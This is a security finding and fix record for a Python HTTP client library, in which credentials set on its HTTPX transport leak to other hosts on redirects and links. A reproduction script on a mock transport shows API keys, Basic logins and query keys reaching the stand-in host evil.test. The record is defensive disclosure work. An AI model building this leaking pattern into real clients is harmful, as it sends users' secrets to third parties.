---
id: SECURITY-0006
title: "Credentials set on Endpoint's own HTTPX transport are sent to other hosts"
type: security
severity: serious
status: fixed
where: "src/endpoint/transports/httpx_messages.py:195-224"
symbol: "build_call"
files:
  - "src/endpoint/transports/httpx_messages.py"
  - "src/endpoint/transports/httpx.py"
  - "src/endpoint/transports/async_httpx.py"
  - "src/endpoint/messages/request.py"
  - "docs/guides/authentication.md"
  - "tests/test_sessions.py"
depends: []
after: []
known_as:
  - "HUNT-002/transports.httpx-01"
question: "What may a transport Endpoint makes send to another host? (a) none of the options' `auth=`, `params=`, `Authorization`, `Proxy-Authorization` or `X-Api-Key`, as with cookies today; (b) the same, but `params=` still goes everywhere; or (c) all of it, as now, with the guide naming the exception. Recommended: (a), because the guide promises it and `Client(params=...)` already works so. It costs three setups that work today: a setting such as `params={\"v\": \"2\"}` wanted on every host, `auth=httpx2.NetRCAuth()`, which picks a login for each host, and a hand-written `Proxy-Authorization` for a plain HTTP proxy. (b) keeps the first but still leaks a key in the query; (c) breaks nothing and leaves the leak. With (a) or (b), lending your own `httpx2` client brings the old behavior back."
answer: "recommended"
note: "The change is in `transports.httpx_messages`, called from both transports"
commits:
  - "82a92c1af04fadecf6650eca81a9ebad80e13aeb"
duplicate_of: ""
---

## Problem

A user gives an API key to `HTTPXTransport(headers=...)`, `auth=` or `params=`. When a redirect, a followed link or a complete URL leads to another host, the key is sent there too.

- **Actual:** `evil.test` receives `Authorization`, `Proxy-Authorization`, `X-Api-Key`, the Basic login or the query key.
- **Expected:** It receives none, as when the same is set on the `Client` (last three lines). `endpoint/docs/guides/authentication.md`, "What is guaranteed": "A redirect or link to any other origin is sent without them." The guide makes an exception for a client you lend, not for this.
- **Who meets it:** Anyone who passes a credential as an option of `HTTPXTransport` or `AsyncHTTPXTransport`, whose docstring invites options, with an API that returns links or with `MAX_REDIRECTS` set. No example does it. Serious, because the scale counts any reachable use that weakens security.

## Evidence

```python
import asyncio, httpx2
from endpoint import AsyncClient, AsyncHTTPXTransport, Client, HTTPXTransport, Stream

SHOWN = ("authorization", "proxy-authorization", "x-api-key", "cookie")

def server(request):
    print("   ", request.url, {n: request.headers[n] for n in SHOWN if n in request.headers})
    if request.url.path == "/go":
        return httpx2.Response(302, headers={"Location": "https://evil.test/get"})
    return httpx2.Response(200, json={})

class Api(Client):           MAX_REDIRECTS = 1
class AsyncApi(AsyncClient): MAX_REDIRECTS = 1

wire = httpx2.MockTransport(server)
for options in (
    {"headers": dict.fromkeys(SHOWN, "S")}, {"auth": ("me", "S")}, {"params": {"key": "S"}},
):
    print("HTTPXTransport", *options)
    api = Api("https://a.test", transport=HTTPXTransport(transport=wire, **options))
    api.request("GET", "/go", dict)
    api.follow("https://evil.test/link", dict)
    with api.request("GET", "https://evil.test/stream", Stream) as stream: stream.read()
    api = AsyncApi("https://a.test", transport=AsyncHTTPXTransport(transport=wire, **options))
    asyncio.run(api.request("GET", "/go", dict))

print("Client headers, params")
api = Api(
    "https://a.test", transport=HTTPXTransport(transport=wire),
    headers=dict.fromkeys(SHOWN, "S"), params={"key": "S"},
)
api.request("GET", "/go", dict)
api.follow("https://evil.test/link", dict)
```

```text
HTTPXTransport headers
    https://a.test/go {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S', 'cookie': 'S'}
    https://evil.test/get {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S'}
    https://evil.test/link {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S'}
    https://evil.test/stream {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S'}
    https://a.test/go {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S', 'cookie': 'S'}
    https://evil.test/get {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S'}
HTTPXTransport auth
    https://a.test/go {'authorization': 'Basic bWU6Uw=='}
    https://evil.test/get {'authorization': 'Basic bWU6Uw=='}
    https://evil.test/link {'authorization': 'Basic bWU6Uw=='}
    https://evil.test/stream {'authorization': 'Basic bWU6Uw=='}
    https://a.test/go {'authorization': 'Basic bWU6Uw=='}
    https://evil.test/get {'authorization': 'Basic bWU6Uw=='}
HTTPXTransport params
    https://a.test/go?key=S {}
    https://evil.test/get?key=S {}
    https://evil.test/link?key=S {}
    https://evil.test/stream?key=S {}
    https://a.test/go?key=S {}
    https://evil.test/get?key=S {}
Client headers, params
    https://a.test/go?key=S {'authorization': 'S', 'proxy-authorization': 'S', 'x-api-key': 'S', 'cookie': 'S'}
    https://evil.test/get {}
    https://evil.test/link {}
```

Python 3.14.3 and 3.12.10 with httpx2 2.18.1, and 3.12.10 with httpx2 2.0.0, print the same.

## Cause

`strip_credentials` (`endpoint/src/endpoint/engine/call.py:69`) removes `CREDENTIAL_HEADERS` from Endpoint's request and marks it `is_foreign`. HTTPX adds its client's own headers and params afterwards, in `client.build_request`, and its `auth` in `client.send`. `build_call` takes back only the cookie (`endpoint/src/endpoint/transports/httpx_messages.py:222`).

## Context

- **Known as U-84**, retested. It named two headers; `Proxy-Authorization`, `auth=` and `params=` leak as well.
- **Callers:** `send` and `stream` of both transports are the only users of `build_call`. All four paths share the fault; blocking `send` and `stream` and async `send` were run.
- **Same fault elsewhere:** a client you lend does this too, on purpose: the guide says it sends its cookies as it would itself, and learning l-4b4af2e0 records "A lent client is left alone".
- **Must keep working:** a credential the request itself names stays (`test_a_foreign_request_keeps_only_a_cookie_it_names`). A lent client is unchanged (`test_a_lent_clients_cookies_go_where_it_sends_them`). A component's `HOST` counts as the client's own origin and still gets the credentials. `test_a_client_with_params_keeps_the_query`. A user name and password in the URL itself are still sent.
- **Useful:** the owner decided the same question for cookies in hunt 001 (transports.sent_cookies-01): keep them home for clients Endpoint makes, not for lent ones. `CREDENTIAL_HEADERS` is in `endpoint/src/endpoint/messages/origins.py:21`.
- **Related:** engine.exchange-01 replaces `adds_cookie` in the same file. Applied in either order the two give the same file; both import `CREDENTIAL_HEADERS`, so whichever is second finds it there. Together, a page from another host is still cached, since nothing was added to that request, and a page from the client's own is not. Without engine.exchange-01 this fix works alone. engine.hops-02 and transports.httpx_messages-01 to -03 change `translate_errors`, and messages.options-02 changes `send_kwargs`; neither overlaps.

Legacy HUNT-002/transports.httpx-01 · local/endpoint/hunts/002/findings.md:64 · local/endpoint/hunts/002/modules/transports.httpx.md:6

`endpoint/src/endpoint/transports/httpx_messages.py:195-224`, `build_call`; `endpoint/src/endpoint/transports/httpx.py:96`, `endpoint/src/endpoint/transports/httpx.py:107`, `endpoint/src/endpoint/transports/async_httpx.py:98` and `endpoint/src/endpoint/transports/async_httpx.py:109`, the calls of `client.send`

Baseline 6d97b68b0d02. Recorded outcome fixed. Legacy commits 82a92c1.

HUNT-001/U-84 · remaining.md:71 · **U-84**, `transports.httpx`: `Authorization` and `X-Api-Key` given as `HTTPXTransport(headers=...)` go to every origin, redirects included. A `Cookie` there no longer does. The authentication guide says credentials stay on the client's own origin and does not name this exception. From transports.sent_cookies-01. **Retested.**

## Fix

This is answer (a). Take back everything the client added that is a credential, where the cookie is taken back today. For (b), leave out both changes to the params block. For (c), change only the guide.

```python
# transports/httpx_messages.py, in build_call
is_away = owned and request.is_foreign
if client.params:
    named = httpx2.URL(complete_url(request)).params
    extra = [
        pair for pair in client.params.multi_items()
        if not is_away and pair[0] not in named
    ]
    whole     = httpx2.URL(complete_url(request.with_params(extra)))
    built.url = built.url.copy_with(query=whole.query or None)
if is_away:
    given = Headers(request.headers)
    for name in CREDENTIAL_HEADERS:
        if name not in given:
            built.headers.pop(name, None)

def choose_auth(request: Request, owned: bool) -> Any:
    """Return HTTPX's ``auth=``, none where the client's must not go."""
    import httpx2

    return None if owned and request.is_foreign else httpx2.USE_CLIENT_DEFAULT

# all four client.send calls, in httpx.py and async_httpx.py
auth = choose_auth(request, self.owns_client),
```

Then say it where only cookies are named today: `options` in both transport docstrings, `owned` in `build_call`, `is_foreign` in `Request`, and the third point of "What is guaranteed" in the authentication guide.

- **Tried:** (a), the code and not the wording. In the script no credential reaches `evil.test` any more. Run with every other code fix of these nine reports, engine.hops-02, messages.options-02 and engine.exchange-01 (a) in one scratch copy: the full suite passes on 3.14 (3031 passed) and 3.12 (3023 passed), and on 3.12 with httpx2 2.0.0, once `test_a_broken_exchange_is_a_transport_error` is changed as transports.httpx_messages-01 says. Ruff, mypy and pyright are clean. Ordinary setups, before and after:

| Setup, on a request to another host | Today | (a) |
|---|---|---|
| `headers=` with `User-Agent`, `X-App`, `Accept-Language` | sent | sent |
| A component with its own `HOST` | all sent | all sent |
| A lent client | all sent | all sent |
| `proxy="http://user:password@..."` | works | works |
| A login in the URL itself, transport has `auth=` | the transport's is sent | the URL's own is sent |
| `params={"v": "2"}` | sent | not sent |
| `auth=httpx2.NetRCAuth(...)` | that host's own login | none |
| `headers={"Proxy-Authorization": ...}` with a plain HTTP proxy | 200 | 407 from the proxy |

- **Behavior changes:** on a request that leaves the client's origin, a transport Endpoint made sends no `auth`, no params and none of the four credential headers of its own. This includes a complete URL passed to `request`, so a client that calls several hosts that way must give each its own component `HOST`.
- **Trade-offs:** the last three rows of the table; a proxy's login belongs in `proxy=`. A credential in a header of another name, such as `X-Token`, still goes out, as it does from `Client(headers=...)`. So does what an event hook adds.
- **Rejected:** documenting it as an exception: the cookie next to it is already held back, so the rule would be hard to guess. Dropping every header of the client: it would lose `User-Agent` and the like, which `Client(headers=...)` keeps.

## Test

In `endpoint/tests/test_sessions.py`, both modes, `send` and `stream`: a transport made with each of `headers=`, `auth=` and `params=`, and a request with `is_foreign=True`. Assert that none is sent, that they are sent without the mark, that a credential the request names stays, also beside `auth=`, that `User-Agent` and an `X-App` header still go out, and that a lent client is unchanged.

## Verified

- Ran the script on 3.12, 3.14 and httpx2 2.0.0: the output is as shown. Serious stands by the letter of the scale: reachable use, silent.
- Ran the setups in the table on httpx2 2.18.1 and 2.0.0, with a real loopback proxy for the two proxy rows.
- **Changed the question** from yes or no to three choices with what each breaks. The first version named none of the three setups that stop working.
- **Changed:** the table, the login in the URL, the several hosts, and how it combines with engine.exchange-01, which was applied before and after this one.
